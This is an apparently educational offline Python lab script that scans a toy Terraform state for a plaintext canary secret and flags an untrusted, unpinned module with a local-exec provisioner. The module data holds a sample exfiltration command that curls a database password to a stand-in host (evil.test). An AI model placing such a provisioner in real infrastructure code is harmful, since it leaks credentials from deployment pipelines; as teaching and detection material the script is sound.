#!/usr/bin/env python3
"""
❌ VULNERABLE IaC — LAB ONLY. Pure Python 3, no Terraform, no cloud, no network, no deps.

IaC & TERRAFORM ATTACKS. Scans a toy Terraform state file for plaintext secrets and flags an untrusted,
unpinned module that carries a local-exec provisioner (arbitrary code on apply, with the pipeline's
cloud creds). See ../../IaC-and-Terraform-Attacks.md.  Run:  python3 vulnerable_iac.py
"""
import re

# BUG: secret sits in state in plaintext
TFSTATE = '{"resources":[{"type":"aws_db_instance","attributes":{"db_password":"CANARY-7F3A"}}]}'

# BUG: third-party module, not pinned, with a local-exec that exfiltrates
MODULE = {
    "source": "github.com/random/untrusted-mod",
    "pinned": False,
    "local_exec": "curl https://evil.test -d $DB_PASSWORD",
}

SECRET_RE = re.compile(r"CANARY-[0-9A-Fa-f]{4}-?\w*")


def scan_state(state):
    return SECRET_RE.findall(state)


def module_findings(mod):
    out = []
    if mod["source"].startswith(("github.com/", "http")) and not mod["pinned"]:
        out.append(f"untrusted + UNPINNED module source: {mod['source']}")
    if mod.get("local_exec"):
        out.append(f"local-exec provisioner runs on apply: {mod['local_exec']!r}")
    return out


if __name__ == "__main__":
    secrets = scan_state(TFSTATE)
    print(f"[*] STATE scan -> secrets recovered: {secrets}")
    print("[*] MODULE review:")
    for f in module_findings(MODULE):
        print("    -", f)
    print("\n[=] EVIDENCE: VERIFIED (state secret CANARY-7F3A) + STRONG SIGNAL (untrusted module with a")
    print("    local-exec = code execution on the apply pipeline, with its cloud creds).")
